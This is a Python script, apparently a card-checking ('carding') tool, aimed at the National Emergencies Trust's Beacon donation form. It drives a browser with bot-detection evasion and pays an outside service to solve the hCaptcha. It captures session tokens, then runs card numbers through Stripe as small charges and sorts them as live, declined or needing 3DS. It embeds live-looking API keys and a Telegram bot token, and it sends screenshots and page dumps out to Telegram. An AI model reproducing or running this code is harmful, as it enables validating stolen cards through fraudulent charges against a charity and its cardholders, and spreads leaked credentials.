#!/usr/bin/env python3
# ============================================================
#  main.py — Beacon Forms (National Emergencies Trust) Checker
#  v9 — Final + auto-dump to Telegram on failure
# ============================================================

import os
import re
import json
import time
import base64
import argparse
import asyncio
import httpx
from datetime import datetime

# ═══════════════════ CONFIG ═══════════════════
BEACON_FORM_URL = "https://nationalemergenciestrust.beaconforms.com/form/07894983"
BEACON_PORTAL_URL = (
    "https://portal.beaconproducts.co.uk/v1/account/"
    "nationalemergenciestrust/form/07894983"
)
STRIPE_PM_URL = "https://api.stripe.com/v1/payment_methods"
STRIPE_PK = "pk_live_czbC8jKqHp2qvIxkSl5I115X"
STRIPE_ACCT = "acct_1IJ40mLBfGBUI6Mo"

NYXOR_BASE = "https://solver.nyxor.shop"
NYXOR_KEY = "nyx_l3WKbEHYW1GQSvSt6ty6yx0B2k29_a980bfac8816"

SESSION_FILE = "beacon_session.json"
SCREENSHOT_DIR = "screenshots"

SHOT_BOT_TOKEN = "7327856614:AAG9fY6rjp_wPKTLNnQCgoZdzagla3h9-80"
SHOT_CHAT_ID = "6843321125"

FORM_ID = 34672
ACCOUNT_ID = 26144
GATEWAY_ID = 1783

DEFAULT_PERSON = {
    "name": {"first": "Wafa", "last": "Bro"},
    "emails": [{"email": "wafabro9870@gmail.com"}],
    "address": [{
        "country_code": "US",
        "country": "United States of America",
        "address_line_one": "45",
        "address_line_two": "46",
        "address_line_three": "56",
        "city": "Los Angeles",
        "postal_code": "90011",
        "region": "CA",
    }],
    "contact_preferences": ["Do not contact"],
}
DEFAULT_DONATION = {
    "amount": {"value": 1.05, "currency": "GBP"},
    "covered_fee_amount": {"value": 0.05, "currency": "GBP"},
    "payment_method": ["Card"],
}

DUMMY_CARD = "4242424242424242|12|30|123"

try:
    from playwright.async_api import async_playwright
    HAS_PLAYWRIGHT = True
except ImportError:
    async_playwright = None
    HAS_PLAYWRIGHT = False


# ═══════════════════ TELEGRAM HELPERS ═══════════════════
async def tg_send_text(text: str):
    try:
        async with httpx.AsyncClient(timeout=30) as client:
            await client.post(
                f"https://api.telegram.org/bot{SHOT_BOT_TOKEN}/sendMessage",
                data={"chat_id": SHOT_CHAT_ID, "text": text[:4000]},
            )
    except Exception:
        pass

async def tg_send_photo(path: str, caption: str = ""):
    try:
        async with httpx.AsyncClient(timeout=60) as client:
            with open(path, "rb") as f:
                await client.post(
                    f"https://api.telegram.org/bot{SHOT_BOT_TOKEN}/sendPhoto",
                    files={"photo": f},
                    data={"chat_id": SHOT_CHAT_ID, "caption": caption[:1000]},
                )
    except Exception:
        pass

async def tg_send_document(path: str, caption: str = ""):
    try:
        async with httpx.AsyncClient(timeout=60) as client:
            with open(path, "rb") as f:
                await client.post(
                    f"https://api.telegram.org/bot{SHOT_BOT_TOKEN}/sendDocument",
                    files={"document": f},
                    data={"chat_id": SHOT_CHAT_ID, "caption": caption[:1000]},
                )
    except Exception:
        pass


# ═══════════════════ NYXOR SOLVER ═══════════════════
async def nyxor_solve(service: str, **data) -> dict:
    headers = {"x-api-key": NYXOR_KEY, "content-type": "application/json"}
    async with httpx.AsyncClient(timeout=60) as client:
        r = await client.post(f"{NYXOR_BASE}/{service}", json=data, headers=headers)
        if r.status_code != 200:
            return {"error": f"nyxor_http_{r.status_code}", "body": r.text[:200]}
        task_id = r.json().get("task_id")
        if not task_id:
            return {"error": "nyxor_no_task_id", "body": r.text[:200]}
        for _ in range(60):
            await asyncio.sleep(3)
            res = await client.get(f"{NYXOR_BASE}/result/{task_id}", headers=headers)
            if res.status_code == 202:
                continue
            if res.status_code == 200:
                return res.json()
            return {"error": f"nyxor_result_http_{res.status_code}", "body": res.text[:200]}
    return {"error": "nyxor_timeout"}


# ═══════════════════ SESSION CLASS ═══════════════════
class BeaconSession:
    def __init__(self, jwt: str, submission_id: str, hcaptcha_token: str,
                 fingerprint: str, person: dict = None, donation: dict = None,
                 gateway_id: int = GATEWAY_ID):
        self.jwt = jwt
        self.submission_id = submission_id
        self.hcaptcha_token = hcaptcha_token
        self.fingerprint = fingerprint
        self.person = person or DEFAULT_PERSON
        self.donation = donation or DEFAULT_DONATION
        self.gateway_id = gateway_id
        self.jwt_iat = None
        self.jwt_exp = None
        self.captcha_ts = time.time()
        self._parse_jwt()

    def _parse_jwt(self):
        try:
            payload = self.jwt.split(".")[1]
            payload += "=" * (-len(payload) % 4)
            d = json.loads(base64.urlsafe_b64decode(payload))
            self.jwt_iat = d.get("iat")
            self.jwt_exp = d.get("exp")
        except Exception:
            pass

    def jwt_valid(self) -> bool:
        if not self.jwt_exp:
            return False
        return time.time() < self.jwt_exp - 60

    def captcha_valid(self, max_age=280) -> bool:
        return (time.time() - self.captcha_ts) < max_age

    def to_dict(self) -> dict:
        return {
            "jwt": self.jwt,
            "submission_id": self.submission_id,
            "hcaptcha_token": self.hcaptcha_token,
            "fingerprint": self.fingerprint,
            "person": self.person,
            "donation": self.donation,
            "gateway_id": self.gateway_id,
            "jwt_iat": self.jwt_iat,
            "jwt_exp": self.jwt_exp,
            "captcha_ts": self.captcha_ts,
        }

    @classmethod
    def from_dict(cls, d: dict) -> "BeaconSession":
        s = cls(
            jwt=d["jwt"],
            submission_id=d["submission_id"],
            hcaptcha_token=d["hcaptcha_token"],
            fingerprint=d["fingerprint"],
            person=d.get("person", DEFAULT_PERSON),
            donation=d.get("donation", DEFAULT_DONATION),
            gateway_id=d.get("gateway_id", GATEWAY_ID),
        )
        s.jwt_iat = d.get("jwt_iat")
        s.jwt_exp = d.get("jwt_exp")
        s.captcha_ts = d.get("captcha_ts", time.time())
        return s


# ═══════════════════ CLASSIFY ═══════════════════
def classify_beacon(status_code: int, body_text: str) -> dict:
    low = (body_text or "").lower()
    try:
        j = json.loads(body_text)
    except Exception:
        j = {}

    if j.get("success") or j.get("charge_id") or '"status":"succeeded"' in low:
        return {"status": "CHARGE", "message": "CHARGE 1.05 GBP", "raw": body_text[:300]}
    if "insufficient" in low:
        return {"status": "LIVE", "message": "INSUFFICIENT_FUNDS", "raw": body_text[:300]}
    if any(k in low for k in ["3ds", "authentication_required", "requires_action", "challenge"]):
        return {"status": "OTP_REQUIRED", "message": "3DS_REQUIRED", "raw": body_text[:300]}
    if any(k in low for k in ["declined", "do not honor", "card_declined", "generic_decline"]):
        return {"status": "DECLINED", "message": "DECLINED", "raw": body_text[:300]}
    return {"status": "ERROR", "message": (body_text or f"HTTP {status_code}")[:200], "raw": body_text[:300]}


# ═══════════════════ CHECKER ═══════════════════
class BeaconChecker:
    def __init__(self, session: BeaconSession, proxy: str = None):
        self.session = session
        self.client = httpx.Client(timeout=40, headers={
            "user-agent": (
                "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
                "(KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36"
            ),
        })
        self.proxy = proxy

    def _tokenize_stripe(self, cc: str, mm: str, yy: str, cvv: str):
        addr = self.session.person["address"][0]
        name = self.session.person["name"]
        data = {
            "type": "card",
            "billing_details[name]": f'{name["first"]} {name["last"]}',
            "billing_details[address][line1]": addr["address_line_one"],
            "billing_details[address][line2]": addr.get("address_line_two", ""),
            "billing_details[address][city]": addr["city"].strip(),
            "billing_details[address][postal_code]": addr["postal_code"],
            "billing_details[address][country]": addr["country_code"],
            "card[number]": cc,
            "card[cvc]": cvv,
            "card[exp_month]": str(int(mm)),
            "card[exp_year]": str(yy),
            "payment_user_agent": "stripe.js/39f32da95d; stripe-js-v3/39f32da95d; split-card-element",
            "referrer": "https://nationalemergenciestrust.beaconforms.com",
            "key": STRIPE_PK,
            "_stripe_account": STRIPE_ACCT,
            "radar_options[hcaptcha_token]": self.session.hcaptcha_token,
        }
        try:
            r = self.client.post(STRIPE_PM_URL, data=data)
            if r.status_code == 200:
                return r.json().get("id"), None
            return None, f"HTTP {r.status_code}: {r.text[:200]}"
        except Exception as e:
            return None, str(e)[:200]

    def _post_charge(self, pm_id: str):
        body = {
            "charge_details": {
                "provider": "stripe",
                "payment_gateway_id": self.session.gateway_id,
                "payment_method_id": pm_id,
            },
            "id": self.session.submission_id,
            "token": self.session.jwt,
            "person": self.session.person,
            "donation_payment": self.session.donation,
            "donation_subscription": None,
            "hcaptcha_token": self.session.hcaptcha_token,
            "is_embedded_form": False,
            "fingerprint": self.session.fingerprint,
        }
        headers = {
            "content-type": "application/json",
            "accept": "application/json, text/plain, */*",
            "origin": "https://nationalemergenciestrust.beaconforms.com",
            "referer": "https://nationalemergenciestrust.beaconforms.com/",
        }
        try:
            r = self.client.post(BEACON_PORTAL_URL, json=body, headers=headers)
            return r.status_code, r.text
        except Exception as e:
            return 0, str(e)[:200]

    def check_card(self, card_input: str) -> dict:
        parts = card_input.replace("/", "|").split("|")
        if len(parts) < 4:
            return {"status": "ERROR", "message": "INVALID_FORMAT", "card": card_input}
        cc, mm, yy, cvv = (p.strip() for p in parts[:4])
        if len(yy) == 2:
            yy = "20" + yy

        t0 = time.time()
        if not self.session.jwt_valid():
            return {"status": "ERROR", "message": "SESSION_EXPIRED_JWT", "card": card_input,
                    "elapsed": round(time.time() - t0, 2)}
        if not self.session.captcha_valid():
            return {"status": "ERROR", "message": "SESSION_EXPIRED_CAPTCHA", "card": card_input,
                    "elapsed": round(time.time() - t0, 2)}

        pm, err = self._tokenize_stripe(cc, mm, yy, cvv)
        if not pm:
            return {"status": "ERROR", "message": f"TOKENIZE_FAIL: {err}", "card": card_input,
                    "elapsed": round(time.time() - t0, 2)}

        sc, body = self._post_charge(pm)
        result = classify_beacon(sc, body)
        result["card"] = card_input
        result["elapsed"] = round(time.time() - t0, 2)
        result["pm_id"] = pm
        return result


# ═══════════════════ SESSION BUILDER ═══════════════════
class BeaconSessionBuilder:
    def __init__(self, debug=True, proxy=None, headless=True,
                 person=None, donation=None):
        self.debug = debug
        self.proxy = proxy
        self.headless = headless
        self.person = person or DEFAULT_PERSON
        self.donation = donation or DEFAULT_DONATION

    def _log(self, m):
        if self.debug:
            print(f"[BEACON-BUILD] {m}", flush=True)

    async def _shot(self, page, name):
        try:
            os.makedirs(SCREENSHOT_DIR, exist_ok=True)
            path = os.path.join(SCREENSHOT_DIR, f"{name}_{int(time.time())}.png")
            await page.screenshot(path=path, full_page=True)
            self._log(f"screenshot → {path}")
            await tg_send_photo(path, caption=f"Beacon: {os.path.basename(path)}")
            return path
        except Exception as e:
            self._log(f"screenshot fail: {e}")
            return None

    async def _dump_page_to_tg(self, page, tag="dump"):
        """يسحب كل الأزرار والحقول والـ iframes ويبعتها كـ JSON على تيليجرام."""
        try:
            data = await page.evaluate("""() => {
                const r = {};
                r.url = location.href;
                r.title = document.title;
                r.buttons = [...document.querySelectorAll('button, [role="button"]')].map((b, i) => ({
                    i, text: (b.innerText||'').trim().slice(0,80),
                    cls: (b.className||'').toString().slice(0,80),
                    visible: b.offsetParent !== null,
                    disabled: b.disabled,
                }));
                r.inputs = [...document.querySelectorAll('input, textarea, select')].map((el, i) => ({
                    i, tag: el.tagName.toLowerCase(), type: el.type || null,
                    name: el.name || null, id: el.id || null,
                    placeholder: el.placeholder || null,
                    aria: el.getAttribute('aria-label'),
                    role: el.getAttribute('role'),
                    labelText: (el.labels && el.labels[0]?.innerText||'').trim().slice(0,80),
                    class: (el.className||'').toString().slice(0,80),
                    visible: el.offsetParent !== null,
                    value: (el.value||'').slice(0,50),
                }));
                r.labels = [...document.querySelectorAll('label')].map((l, i) => ({
                    i, text: (l.innerText||'').trim().slice(0,80),
                    for: l.htmlFor || null,
                    cls: (l.className||'').toString().slice(0,60),
                }));
                r.iframes = [...document.querySelectorAll('iframe')].map((f, i) => ({
                    i, src: (f.src||'').slice(0,150), name: f.name||null,
                    title: f.title||null, visible: f.offsetParent !== null,
                }));
                r.checkboxes = [...document.querySelectorAll('input[type="checkbox"]')].map((el, i) => ({
                    i, checked: el.checked, id: el.id||null,
                    label: (el.labels && el.labels[0]?.innerText||'').trim().slice(0,80),
                }));
                r.selected_country = document.querySelector('div[role="combobox"]')?.innerText || null;
                return r;
            }""")
            path = os.path.join(SCREENSHOT_DIR, f"{tag}_{int(time.time())}.json")
            os.makedirs(SCREENSHOT_DIR, exist_ok=True)
            with open(path, "w") as f:
                json.dump(data, f, indent=2, ensure_ascii=False)
            await tg_send_document(path, caption=f"Beacon {tag}")
            self._log(f"dumped page → {path}")
            return path
        except Exception as e:
            self._log(f"dump_page fail: {e}")
            await tg_send_text(f"[BEACON] dump fail: {e}")
            return None

    async def _frame_title(self, frame) -> str:
        try:
            t = await frame.title()
            return (t or "").lower()
        except Exception:
            return ""

    def _collect_frames(self, page):
        all_f = list(page.frames)
        try:
            for f in list(page.frames):
                if hasattr(f, "child_frames"):
                    for cf in f.child_frames:
                        if cf not in all_f:
                            all_f.append(cf)
        except Exception:
            pass
        return all_f

    async def build(self, dummy_card: str = DUMMY_CARD) -> BeaconSession:
        if not HAS_PLAYWRIGHT:
            raise RuntimeError("playwright not installed")

        captured = {"jwt": None, "submission_id": None,
                    "hcaptcha_token": None, "fingerprint": None}
        portal_requests = []
        portal_responses = []

        async with async_playwright() as pw:
            launch_args = [
                "--no-sandbox", "--disable-setuid-sandbox", "--disable-dev-shm-usage",
                "--disable-gpu", "--disable-blink-features=AutomationControlled",
                "--window-size=430,932",
            ]
            proxy_cfg = None
            if self.proxy:
                launch_args.append(f"--proxy-server={self.proxy}")
                proxy_cfg = {"server": self.proxy}

            browser = await pw.chromium.launch(headless=self.headless, args=launch_args)
            try:
                ctx_kwargs = dict(
                    user_agent=(
                        "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
                        "(KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36"
                    ),
                    viewport={"width": 430, "height": 932},
                    locale="en-US",
                    timezone_id="America/New_York",
                    is_mobile=True,
                    has_touch=True,
                    device_scale_factor=2,
                )
                if proxy_cfg:
                    ctx_kwargs["proxy"] = proxy_cfg
                ctx = await browser.new_context(**ctx_kwargs)
                await ctx.add_init_script("""
                    Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
                    Object.defineProperty(navigator, 'plugins', {get: () => [1,2,3,4,5]});
                    Object.defineProperty(navigator, 'languages', {get: () => ['en-US','en']});
                    Object.defineProperty(navigator, 'hardwareConcurrency', {get: () => 8});
                    window.__beacon_fetches = [];
                    const _fetch = window.fetch;
                    window.fetch = function(...a) {
                        try {
                            window.__beacon_fetches.push({
                                url: typeof a[0]==='string'?a[0]:(a[0]&&a[0].url),
                                method: (a[1]&&a[1].method)||'GET',
                                body: (a[1]&&a[1].body)||null
                            });
                        } catch(e){}
                        return _fetch.apply(this, a);
                    };
                """)
                page = await ctx.new_page()

                async def on_request(req):
                    url = req.url
                    if "portal.beaconproducts.co.uk" in url and "/form/" in url and req.method == "POST":
                        try:
                            pd = req.post_data
                            if pd:
                                portal_requests.append(pd)
                                j = json.loads(pd)
                                captured["jwt"] = j.get("token")
                                captured["submission_id"] = j.get("id")
                                captured["hcaptcha_token"] = j.get("hcaptcha_token")
                                captured["fingerprint"] = j.get("fingerprint")
                                self._log(f"✓ captured /portal POST: sub={captured['submission_id']}")
                        except Exception as e:
                            self._log(f"portal parse err: {e}")

                async def on_response(resp):
                    try:
                        if "portal.beaconproducts.co.uk" in resp.url and "/form/" in resp.url:
                            body = await resp.text()
                            portal_responses.append({"status": resp.status, "body": body})
                            self._log(f"✓ /portal RESPONSE: status={resp.status} body={body[:200]}")
                    except Exception as e:
                        self._log(f"resp parse err: {e}")

                page.on("request", on_request)
                page.on("response", on_response)

                await page.goto(BEACON_FORM_URL, wait_until="domcontentloaded", timeout=60000)
                await page.wait_for_timeout(4000)
                self._log("page loaded")

                # ─── helpers ───
                async def click_text(text, timeout=6000):
                    try:
                        btn = page.locator(f'button:has-text("{text}")').first
                        if await btn.count() > 0:
                            await btn.scroll_into_view_if_needed()
                            await page.wait_for_timeout(200)
                            await btn.click(timeout=timeout)
                            self._log(f"clicked '{text}'")
                            return True
                    except Exception as e:
                        self._log(f"click_text '{text}' fail: {e}")
                    return False

                async def fill_by_label(label_text, value):
                    """3 استراتيجيات: aria-label، placeholder، label→following::input."""
                    if not value:
                        return False
                    # 1) aria-label
                    for sel in [
                        f'input[aria-label*="{label_text}" i]',
                        f'input[placeholder*="{label_text}" i]',
                    ]:
                        try:
                            loc = page.locator(sel).first
                            if await loc.count() > 0:
                                await loc.scroll_into_view_if_needed()
                                await loc.click()
                                await page.wait_for_timeout(100)
                                await loc.fill("")
                                await loc.type(value, delay=30)
                                self._log(f"filled '{label_text}' (aria/placeholder) = {value}")
                                return True
                        except Exception:
                            continue
                    # 2) label → following::input
                    try:
                        lbl = page.locator(f'label:has-text("{label_text}")').first
                        if await lbl.count() > 0:
                            inp = lbl.locator('xpath=following::input[1]').first
                            if await inp.count() > 0:
                                await inp.scroll_into_view_if_needed()
                                await inp.click()
                                await page.wait_for_timeout(100)
                                await inp.fill("")
                                await inp.type(value, delay=30)
                                self._log(f"filled '{label_text}' (label→input) = {value}")
                                return True
                    except Exception as e:
                        self._log(f"fill_by_label '{label_text}' fallback err: {e}")
                    self._log(f"fill_by_label '{label_text}' FAILED")
                    return False

                async def select_mui_dropdown(label_text, option_text):
                    """MUI Select — يقبل combobox أو button."""
                    try:
                        opened = False
                        for role in ["combobox", "button", "listbox"]:
                            try:
                                cands = page.locator(f'div[role="{role}"]')
                                cnt = await cands.count()
                                for i in range(cnt):
                                    c = cands.nth(i)
                                    try:
                                        # تأكد إنه جوه FormControl فيه label بـ label_text
                                        parent = c.locator(
                                            f'xpath=ancestor::div[contains(@class,"MuiFormControl")][.//label[contains(text(),"{label_text}")]]'
                                        ).first
                                        if await parent.count() > 0:
                                            await c.scroll_into_view_if_needed()
                                            await c.click()
                                            await page.wait_for_timeout(500)
                                            opened = True
                                            break
                                    except Exception:
                                        continue
                                if opened:
                                    break
                            except Exception:
                                continue
                        if not opened:
                            self._log(f"select '{label_text}' — div not found")
                            return False
                        # اختار option
                        for opt_sel in [
                            f'li[role="option"]:has-text("{option_text}")',
                            f'div[role="option"]:has-text("{option_text}")',
                            f'li:has-text("{option_text}")',
                        ]:
                            try:
                                opt = page.locator(opt_sel).first
                                if await opt.count() > 0:
                                    await opt.scroll_into_view_if_needed()
                                    await opt.click()
                                    await page.wait_for_timeout(300)
                                    self._log(f"selected '{option_text}'")
                                    return True
                            except Exception:
                                continue
                        self._log(f"option '{option_text}' not found")
                        return False
                    except Exception as e:
                        self._log(f"select_mui_dropdown err: {e}")
                        return False

                async def find_stripe_frames():
                    card_frame = exp_frame = cvc_frame = None
                    for f in self._collect_frames(page):
                        fu = (f.url or "")
                        if "js.stripe.com" not in fu:
                            continue
                        try:
                            if card_frame is None and await f.locator(
                                'input[name="cardnumber"], input[name="cardNumber"], '
                                'input[autocomplete="cc-number"]'
                            ).count() > 0:
                                card_frame = f
                                continue
                            if exp_frame is None and await f.locator(
                                'input[name="exp-date"], input[name="expDate"], '
                                'input[name="expiry"], input[autocomplete="cc-exp"]'
                            ).count() > 0:
                                exp_frame = f
                                continue
                            if cvc_frame is None and await f.locator(
                                'input[name="cvc"], input[name="cvv"], input[name="cvcNumber"], '
                                'input[autocomplete="cc-csc"]'
                            ).count() > 0:
                                cvc_frame = f
                                continue
                        except Exception:
                            continue
                    # fallback بالـ title
                    if not (card_frame and exp_frame and cvc_frame):
                        for f in self._collect_frames(page):
                            if "js.stripe.com" not in (f.url or ""):
                                continue
                            t = await self._frame_title(f)
                            if card_frame is None and ("card number" in t or "cardnumber" in t):
                                card_frame = f
                            elif exp_frame is None and ("expiration" in t or "expiry" in t):
                                exp_frame = f
                            elif cvc_frame is None and "cvc" in t:
                                cvc_frame = f
                    return card_frame, exp_frame, cvc_frame

                # ─── 1. SINGLE ───
                await click_text("SINGLE")
                await page.wait_for_timeout(800)

                # ─── 2. OTHER + amount ───
                await click_text("OTHER")
                await page.wait_for_timeout(800)
                try:
                    amt = page.locator('input[placeholder*="Enter your own amount" i]').first
                    if await amt.count() > 0:
                        await amt.scroll_into_view_if_needed()
                        await amt.click()
                        await amt.fill("")
                        await amt.type("1.00", delay=40)
                        self._log("amount = 1.00")
                except Exception as e:
                    self._log(f"amount err: {e}")
                await page.wait_for_timeout(500)

                # ─── 3. name + email ───
                first = self.person["name"]["first"]
                last = self.person["name"]["last"]
                email = self.person["emails"][0]["email"]

                ok1 = await fill_by_label("First name", first)
                ok2 = await fill_by_label("Last name", last)
                ok3 = await fill_by_label("Email address", email)
                if not (ok1 and ok2 and ok3):
                    self._log(f"name/email fail: first={ok1} last={ok2} email={ok3}")
                    await self._dump_page_to_tg(page, "name_email_fail")
                await page.wait_for_timeout(600)

                # ─── 4. fees checkbox ───
                try:
                    fees_cb = page.locator('input[type="checkbox"]').nth(8)
                    if await fees_cb.count() > 0:
                        if not await fees_cb.is_checked():
                            await fees_cb.click()
                            self._log("fees checkbox enabled")
                except Exception as e:
                    self._log(f"fees checkbox err: {e}")

                # ─── 5. CREDIT / DEBIT CARD — مرة واحدة بس ───
                await click_text("CREDIT / DEBIT CARD")
                await page.wait_for_timeout(3000)

                # ─── 6. Stripe iframes — انتظر بدون retry click ───
                card_frame = exp_frame = cvc_frame = None
                for attempt in range(60):  # 30s
                    card_frame, exp_frame, cvc_frame = await find_stripe_frames()
                    if card_frame and exp_frame and cvc_frame:
                        break
                    if attempt == 20:
                        self._log(f"still waiting for stripe frames (card={bool(card_frame)} exp={bool(exp_frame)} cvc={bool(cvc_frame)})")
                    if attempt == 40:
                        self._log("scroll down to card section...")
                        try:
                            await page.evaluate("window.scrollTo(0, document.body.scrollHeight * 0.6)")
                        except Exception:
                            pass
                    await page.wait_for_timeout(500)

                if not (card_frame and exp_frame and cvc_frame):
                    await self._shot(page, "no_stripe_frames_final")
                    await self._dump_page_to_tg(page, "no_stripe_frames")
                    raise RuntimeError("Stripe iframes not found after 30s")

                self._log("✓ Stripe iframes found")

                # ─── 7. type card ───
                dummy_parts = dummy_card.split("|")
                cc, mm, yy, cvv = dummy_parts[0], dummy_parts[1], dummy_parts[2][-2:], dummy_parts[3]

                async def type_card_field(frame, selectors, value):
                    for sel in selectors:
                        try:
                            loc = frame.locator(sel).first
                            if await loc.count() > 0:
                                await loc.click()
                                await page.wait_for_timeout(150)
                                await page.keyboard.press("Control+A")
                                await page.keyboard.press("Delete")
                                await page.wait_for_timeout(100)
                                await page.keyboard.type(value, delay=50)
                                await page.keyboard.press("Tab")
                                await page.wait_for_timeout(200)
                                return True
                        except Exception:
                            continue
                    return False

                await type_card_field(card_frame,
                    ['input[name="cardnumber"]', 'input[name="cardNumber"]',
                     'input[autocomplete="cc-number"]', 'input'], cc)
                await type_card_field(exp_frame,
                    ['input[name="exp-date"]', 'input[name="expDate"]',
                     'input[autocomplete="cc-exp"]', 'input'], f"{mm}/{yy}")
                await type_card_field(cvc_frame,
                    ['input[name="cvc"]', 'input[name="cvv"]',
                     'input[autocomplete="cc-csc"]', 'input'], cvv)
                await page.wait_for_timeout(800)
                self._log("✓ card fields typed")

                # ─── 8. address ───
                addr = self.person["address"][0]
                await fill_by_label("Address line one", addr["address_line_one"])
                await fill_by_label("Address line two", addr.get("address_line_two", ""))
                await fill_by_label("Address line three", addr.get("address_line_three", ""))
                await fill_by_label("City", addr["city"])
                await fill_by_label("Postcode", addr["postal_code"])

                # ─── 9. Country ───
                await select_mui_dropdown("Country", "United States")

                # ─── 10. State ───
                await select_mui_dropdown("State", "California")

                # ─── 11. Do not contact ───
                try:
                    all_cbs = page.locator('input[type="checkbox"]')
                    cb_count = await all_cbs.count()
                    if cb_count > 0:
                        last_cb = all_cbs.nth(cb_count - 1)
                        if await last_cb.count() > 0:
                            try:
                                checked = await last_cb.is_checked()
                            except Exception:
                                checked = False
                            if not checked:
                                await last_cb.scroll_into_view_if_needed()
                                try:
                                    await last_cb.click(force=True)
                                except Exception:
                                    await last_cb.click()
                                self._log("Do not contact clicked")
                except Exception as e:
                    self._log(f"DNC err: {e}")

                await page.wait_for_timeout(800)

                # ─── 12. hCaptcha ───
                try:
                    hc_sitekey = None
                    hc_frames = []
                    for f in self._collect_frames(page):
                        if "hcaptcha.com" in (f.url or ""):
                            hc_frames.append(f)
                            m = re.search(r'[?&#]sitekey=([a-f0-9-]{36})', f.url or "")
                            if m:
                                hc_sitekey = m.group(1)
                    if hc_frames:
                        self._log(f"hCaptcha iframes: {len(hc_frames)}, sitekey={hc_sitekey}")
                    if hc_sitekey:
                        res = await nyxor_solve("hcaptcha", url=BEACON_FORM_URL, sitekey=hc_sitekey)
                        hc_token = res.get("token")
                        if hc_token:
                            self._log(f"✓ hCaptcha solved len={len(hc_token)}")
                            await page.evaluate("""(tok) => {
                                const ta = document.querySelector('textarea[name="h-captcha-response"]');
                                if (ta) { ta.value = tok; ta.dispatchEvent(new Event('input', {bubbles:true})); }
                            }""", hc_token)
                            await page.wait_for_timeout(500)
                except Exception as e:
                    self._log(f"hcaptcha step err: {e}")

                # ─── 13. Submit ───
                await click_text("COMPLETE MY DONATION")
                self._log("submitted, waiting for /portal request...")

                # ─── 14. انتظر /portal — 9 دقايق ───
                max_wait = 9 * 60
                waited = 0
                shot_at = {60, 180, 360, 500}
                shot_taken = set()
                while waited < max_wait:
                    await page.wait_for_timeout(1000)
                    waited += 1
                    if captured["jwt"] and captured["submission_id"]:
                        self._log(f"✓ /portal captured after {waited}s")
                        break
                    if waited in shot_at and waited not in shot_taken:
                        await self._shot(page, f"wait_{waited}s")
                        shot_taken.add(waited)
                    if waited % 30 == 0 and waited > 60 and not captured["jwt"]:
                        self._log(f"retry submit at {waited}s")
                        await click_text("COMPLETE MY DONATION")
                    if waited % 60 == 0:
                        self._log(f"still waiting {waited}s / {max_wait}s")

                # ─── 15. انتظر الـ response — 9 دقايق ───
                if captured["jwt"] and not portal_responses:
                    self._log("waiting for /portal response (up to 9 min)...")
                    for i in range(540):
                        await page.wait_for_timeout(1000)
                        if portal_responses:
                            break
                        if i % 60 == 0 and i > 0:
                            self._log(f"response wait: {i}s")
                    if not portal_responses:
                        await self._shot(page, "no_response_after_9min")
                        self._log("WARNING: /portal sent but no response captured after 9min")

                if not captured["jwt"]:
                    await self._shot(page, "no_portal_request")
                    await self._dump_page_to_tg(page, "no_portal_request")
                    try:
                        fetches = await page.evaluate("() => window.__beacon_fetches || []")
                        self._log(f"captured fetches: {len(fetches)}")
                        for f in fetches[-10:]:
                            self._log(f"  fetch: {f.get('method')} {f.get('url')} body={str(f.get('body'))[:200]}")
                    except Exception:
                        pass

            finally:
                try:
                    await browser.close()
                except Exception:
                    pass

        if not captured["jwt"] and portal_requests:
            try:
                j = json.loads(portal_requests[0])
                captured["jwt"] = j.get("token")
                captured["submission_id"] = j.get("id")
                captured["hcaptcha_token"] = j.get("hcaptcha_token")
                captured["fingerprint"] = j.get("fingerprint")
            except Exception:
                pass

        if not captured["jwt"]:
            raise RuntimeError(
                "Beacon session build failed: no /portal request captured. "
                "Check screenshots + dump JSON on Telegram."
            )

        session = BeaconSession(
            jwt=captured["jwt"],
            submission_id=captured["submission_id"],
            hcaptcha_token=captured["hcaptcha_token"],
            fingerprint=captured["fingerprint"],
            person=self.person,
            donation=self.donation,
        )
        self._log(f"✓ session built: sub={session.submission_id}, exp={session.jwt_exp}")

        if portal_responses:
            resp = portal_responses[-1]
            self._log(f"portal response: status={resp['status']} body={resp['body'][:300]}")

        return session


# ═══════════════════ SESSION MANAGER ═══════════════════
class SessionManager:
    def __init__(self, session_file=SESSION_FILE, debug=True, proxy=None):
        self.file = session_file
        self.debug = debug
        self.proxy = proxy
        self.session: BeaconSession | None = None
        self._load()

    def _load(self):
        if os.path.exists(self.file):
            try:
                d = json.load(open(self.file))
                s = BeaconSession.from_dict(d)
                if s.jwt_valid() and s.captcha_valid():
                    self.session = s
                    print(f"[J] loaded session: sub={s.submission_id}, exp={s.jwt_exp}")
            except Exception as e:
                if self.debug:
                    print(f"[J] load session fail: {e}")

    def _save(self):
        if self.session:
            with open(self.file, "w") as f:
                json.dump(self.session.to_dict(), f, indent=2)

    def is_valid(self) -> bool:
        return bool(self.session and self.session.jwt_valid() and self.session.captcha_valid())

    async def ensure(self, force_rebuild=False) -> BeaconSession:
        if not force_rebuild and self.is_valid():
            return self.session
        builder = BeaconSessionBuilder(debug=self.debug, proxy=self.proxy)
        self.session = await builder.build()
        self._save()
        return self.session

    def invalidate(self):
        self.session = None
        try:
            if os.path.exists(self.file):
                os.remove(self.file)
        except Exception:
            pass


# ═══════════════════ TOP-LEVEL API ═══════════════════
async def beacon_check_card(card_input: str, manager: SessionManager,
                            proxy: str = None) -> dict:
    try:
        session = await manager.ensure()
    except Exception as e:
        return {"status": "ERROR", "message": f"SESSION_BUILD_FAIL: {e}",
                "card": card_input, "elapsed": 0}

    checker = BeaconChecker(session, proxy=proxy)
    result = checker.check_card(card_input)

    if result.get("message") in ("SESSION_EXPIRED_JWT", "SESSION_EXPIRED_CAPTCHA"):
        manager.invalidate()
        try:
            session = await manager.ensure(force_rebuild=True)
            checker = BeaconChecker(session, proxy=proxy)
            result = checker.check_card(card_input)
        except Exception as e:
            return {"status": "ERROR", "message": f"SESSION_REBUILD_FAIL: {e}",
                    "card": card_input, "elapsed": 0}

    return result


# ═══════════════════ CLI ═══════════════════
async def _cli():
    ap = argparse.ArgumentParser()
    ap.add_argument("--card", help="num|mm|yy|cvv")
    ap.add_argument("--build", action="store_true")
    ap.add_argument("--debug", action="store_true")
    ap.add_argument("--proxy", default=None)
    ap.add_argument("--fresh", action="store_true")
    args = ap.parse_args()

    mgr = SessionManager(debug=args.debug, proxy=args.proxy)
    if args.fresh:
        mgr.invalidate()

    if args.build:
        print("[J] building session...")
        s = await mgr.ensure(force_rebuild=True)
